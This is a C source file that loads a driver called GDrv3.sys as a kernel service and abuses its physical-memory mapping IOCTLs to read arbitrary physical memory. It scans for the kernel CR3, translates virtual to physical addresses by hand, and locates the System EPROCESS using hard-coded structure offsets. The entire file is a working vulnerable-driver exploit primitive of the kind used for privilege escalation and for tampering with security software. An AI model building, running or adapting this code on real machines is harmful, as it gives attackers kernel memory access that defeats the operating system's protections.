/* test_cr3.c — Find kernel CR3 using GDrv3.sys SAFE map/unmap IOCTLs.
 * Uses IOCTL_MAP_PHYS (0xC350200C) which calls ZwMapViewOfSection —
 * returns error for bad pages instead of BSODing like MmMapIoSpace.
 */
#include <windows.h>
#include <winioctl.h>
#include <psapi.h>
#include <stdio.h>
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "advapi32.lib")

#define IOCTL_MAP   CTL_CODE(0xC350, 0x803, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_UNMAP CTL_CODE(0xC350, 0x804, METHOD_BUFFERED, FILE_ANY_ACCESS)

static HANDLE g_dev = INVALID_HANDLE_VALUE;

static int rp(unsigned long long pa, void* buf, unsigned long size) {
    unsigned long long page_base = pa & ~0xFFFULL;
    unsigned long page_off = (unsigned long)(pa & 0xFFF);
    struct { unsigned long long offset; unsigned long long size; } mi = { page_base, 0x1000 };
    struct { unsigned long long base; unsigned long long actual; } mo = { 0 };
    DWORD ret = 0;
    if (!DeviceIoControl(g_dev, IOCTL_MAP, &mi, 16, &mo, 16, &ret, NULL) || !mo.base)
        return 0;
    unsigned long avail = 0x1000 - page_off;
    if (size > avail) size = avail;
    memcpy(buf, (unsigned char*)(uintptr_t)mo.base + page_off, size);
    struct { unsigned long long addr; unsigned long long pad; } ui = { mo.base, 0 };
    DeviceIoControl(g_dev, IOCTL_UNMAP, &ui, 16, NULL, 0, &ret, NULL);
    return 1;
}

int main(void) {
    SC_HANDLE scm, svc;
    char dir[MAX_PATH];
    wchar_t wp[MAX_PATH];
    unsigned long long kbase = 0, sys_cr3 = 0;
    int nt_idx;

    printf("=== Kernel CR3 finder (safe MAP IOCTL) ===\n");

    scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    GetModuleFileNameA(NULL, dir, MAX_PATH);
    { char* s = strrchr(dir, '\\'); if (s) *(s+1) = 0; }
    { char p[MAX_PATH]; sprintf_s(p, sizeof(p), "%sGDrv3.sys", dir);
      MultiByteToWideChar(CP_ACP, 0, p, -1, wp, MAX_PATH); }
    svc = CreateServiceW(scm, L"GIOV3", L"GIOV3", SERVICE_ALL_ACCESS,
        SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE, wp, 0,0,0,0,0);
    if (!svc) svc = OpenServiceW(scm, L"GIOV3", SERVICE_ALL_ACCESS);
    if (!svc) { printf("[-] no svc\n"); return 1; }
    StartServiceW(svc, 0, NULL);

    g_dev = CreateFileW(L"\\\\.\\GIOV3", GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (g_dev == INVALID_HANDLE_VALUE) { printf("[-] no dev\n"); goto done; }
    printf("[+] GIOV3 open\n");

    /* Test safe read */
    { unsigned char t[8] = {}; 
      if (!rp(0x1000, t, 8)) { printf("[-] MAP IOCTL failed\n"); goto done; }
      printf("[+] phys read: %02X%02X%02X%02X\n", t[0],t[1],t[2],t[3]); }

    /* Find ntoskrnl */
    { LPVOID d[1024]; DWORD n; EnumDeviceDrivers(d, sizeof(d), &n);
      for (DWORD i = 0; i < n/sizeof(LPVOID); i++) {
          char nm[256]; GetDeviceDriverBaseNameA(d[i], nm, 256);
          if (!_stricmp(nm, "ntoskrnl.exe")) { kbase = (unsigned long long)d[i]; break; }
      }
    }
    nt_idx = (int)((kbase >> 39) & 0x1FF);
    printf("[+] ntoskrnl @ 0x%llX, PML4[%d]\n", kbase, nt_idx);

    /* Scan for kernel CR3: find a PML4 page where entry[nt_idx] is present
     * AND following the page tables leads to ntoskrnl's MZ header. */
    printf("[*] Scanning physical memory for kernel page tables...\n");
    {
        unsigned char page[0x1000];
        unsigned long long pa;
        int candidates = 0;
        for (pa = 0x1000; pa < 0x4000000; pa += 0x1000) {
            unsigned long long* e;
            unsigned long long pdpte, pde, pte, fpa = 0;
            unsigned short mz = 0;

            if (!rp(pa, page, 0x1000)) continue;
            e = (unsigned long long*)page;

            /* Must have ntoskrnl PML4 entry present */
            if (!(e[nt_idx] & 1)) continue;

            /* Walk page tables to verify this CR3 maps ntoskrnl */
            if (!rp((e[nt_idx] & 0x000FFFFFFFFFF000ULL) + ((kbase >> 30) & 0x1FF) * 8, &pdpte, 8))
                continue;
            if (!(pdpte & 1)) continue;

            if (pdpte & 0x80) {
                fpa = (pdpte & 0x000FFFFFC0000000ULL) + (kbase & 0x3FFFFFFFULL);
            } else {
                if (!rp((pdpte & 0x000FFFFFFFFFF000ULL) + ((kbase >> 21) & 0x1FF) * 8, &pde, 8))
                    continue;
                if (!(pde & 1)) continue;
                if (pde & 0x80) {
                    fpa = (pde & 0x000FFFFFFFE00000ULL) + (kbase & 0x1FFFFFULL);
                } else {
                    if (!rp((pde & 0x000FFFFFFFFFF000ULL) + ((kbase >> 12) & 0x1FF) * 8, &pte, 8))
                        continue;
                    if (!(pte & 1)) continue;
                    fpa = (pte & 0x000FFFFFFFFFF000ULL) + (kbase & 0xFFFULL);
                }
            }

            if (!fpa || fpa > 0x800000000ULL) continue; /* sanity: < 32GB */
            if (!rp(fpa, &mz, 2)) continue;

            if (mz == 0x5A4D) {
                sys_cr3 = pa;
                printf("[+] KERNEL CR3 = 0x%llX (ntoskrnl PA=0x%llX, MZ OK)\n", pa, fpa);
                break;
            }
            candidates++;
            if (candidates <= 5)
                printf("  skip 0x%llX -> PA 0x%llX MZ=0x%X\n", pa, fpa, mz);
        }
    }

    if (!sys_cr3) {
        printf("[-] Kernel CR3 not found in 64MB scan\n");
        goto done;
    }

    /* Bonus: walk EPROCESS list to show processes */
    printf("\n[*] Walking EPROCESS list...\n");
    {
        HMODULE uNt = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
        if (uNt) {
            FARPROC pSys = GetProcAddress(uNt, "PsInitialSystemProcess");
            if (pSys) {
                unsigned long long off = (unsigned long long)pSys - (unsigned long long)uNt;
                unsigned long long kva = kbase + off;
                /* Translate PsInitialSystemProcess VA to PA */
                unsigned long long psis_pa = 0;
                /* Full walk for this address */
                { unsigned long long pml4e = 0;
                  unsigned char pml4_page[0x1000];
                  rp(sys_cr3, pml4_page, 0x1000);
                  pml4e = ((unsigned long long*)pml4_page)[(kva >> 39) & 0x1FF];
                  if (pml4e & 1) {
                      unsigned long long pdpte = 0;
                      rp((pml4e & 0x000FFFFFFFFFF000ULL) + ((kva >> 30) & 0x1FF) * 8, &pdpte, 8);
                      if (pdpte & 1) {
                          if (pdpte & 0x80) psis_pa = (pdpte & 0x000FFFFFC0000000ULL) + (kva & 0x3FFFFFFFULL);
                          else {
                              unsigned long long pde = 0;
                              rp((pdpte & 0x000FFFFFFFFFF000ULL) + ((kva >> 21) & 0x1FF) * 8, &pde, 8);
                              if (pde & 1) {
                                  if (pde & 0x80) psis_pa = (pde & 0x000FFFFFFFE00000ULL) + (kva & 0x1FFFFFULL);
                                  else {
                                      unsigned long long pte = 0;
                                      rp((pde & 0x000FFFFFFFFFF000ULL) + ((kva >> 12) & 0x1FF) * 8, &pte, 8);
                                      if (pte & 1) psis_pa = (pte & 0x000FFFFFFFFFF000ULL) + (kva & 0xFFFULL);
                                  }
                              }
                          }
                      }
                  }
                }
                if (psis_pa) {
                    unsigned long long sysEproc = 0;
                    rp(psis_pa, &sysEproc, 8);
                    printf("[+] System EPROCESS = 0x%llX\n", sysEproc);
                    /* Try offset tables */
                    int offs[][4] = {{0x448,0x440,0x028,0x5A8},{0x448,0x440,0x028,0x5B0},{0x448,0x440,0x028,0x5A0}};
                    int t;
                    for (t = 0; t < 3; t++) {
                        /* Read PID at eproc+offs[t][1] via VA translation */
                        unsigned long long pid_va = sysEproc + offs[t][1];
                        /* Quick VA->PA helper inline */
                        unsigned long long pp = 0;
                        { unsigned long long p4=0,p3=0,p2=0,p1=0;
                          unsigned char p4p[0x1000]; rp(sys_cr3, p4p, 0x1000);
                          p4=((unsigned long long*)p4p)[(pid_va>>39)&0x1FF];
                          if(p4&1){rp((p4&0xFFFFFFFFF000ULL)+((pid_va>>30)&0x1FF)*8,&p3,8);
                          if(p3&1){if(p3&0x80)pp=(p3&0xFFFFC0000000ULL)+(pid_va&0x3FFFFFFFULL);
                          else{rp((p3&0xFFFFFFFFF000ULL)+((pid_va>>21)&0x1FF)*8,&p2,8);
                          if(p2&1){if(p2&0x80)pp=(p2&0xFFFFFFE00000ULL)+(pid_va&0x1FFFFFULL);
                          else{rp((p2&0xFFFFFFFFF000ULL)+((pid_va>>12)&0x1FF)*8,&p1,8);
                          if(p1&1)pp=(p1&0xFFFFFFFFF000ULL)+(pid_va&0xFFFULL);}}}}}}
                        if (pp) {
                            unsigned long pid = 0;
                            rp(pp, &pid, 4);
                            if (pid == 4) {
                                /* Read name */
                                unsigned long long nm_va = sysEproc + offs[t][3];
                                unsigned long long np = 0;
                                { unsigned long long p4=0,p3=0,p2=0,p1=0;
                                  unsigned char p4p[0x1000]; rp(sys_cr3, p4p, 0x1000);
                                  p4=((unsigned long long*)p4p)[(nm_va>>39)&0x1FF];
                                  if(p4&1){rp((p4&0xFFFFFFFFF000ULL)+((nm_va>>30)&0x1FF)*8,&p3,8);
                                  if(p3&1){if(p3&0x80)np=(p3&0xFFFFC0000000ULL)+(nm_va&0x3FFFFFFFULL);
                                  else{rp((p3&0xFFFFFFFFF000ULL)+((nm_va>>21)&0x1FF)*8,&p2,8);
                                  if(p2&1){if(p2&0x80)np=(p2&0xFFFFFFE00000ULL)+(nm_va&0x1FFFFFULL);
                                  else{rp((p2&0xFFFFFFFFF000ULL)+((nm_va>>12)&0x1FF)*8,&p1,8);
                                  if(p1&1)np=(p1&0xFFFFFFFFF000ULL)+(nm_va&0xFFFULL);}}}}}}
                                if (np) {
                                    char nm[16] = {}; rp(np, nm, 15); nm[15] = 0;
                                    printf("[+] PID 4 name='%s' (offsets %X/%X/%X/%X) MATCH!\n",
                                        nm, offs[t][0], offs[t][1], offs[t][2], offs[t][3]);
                                }
                                break;
                            }
                        }
                    }
                }
            }
            FreeLibrary(uNt);
        }
    }

    printf("\n[+] DONE\n");

done:
    if (g_dev != INVALID_HANDLE_VALUE) CloseHandle(g_dev);
    if (svc) {
        SERVICE_STATUS ss;
        ControlService(svc, SERVICE_CONTROL_STOP, &ss);
        DeleteService(svc); CloseServiceHandle(svc);
    }
    if (scm) CloseServiceHandle(scm);
    return sys_cr3 ? 0 : 1;
}
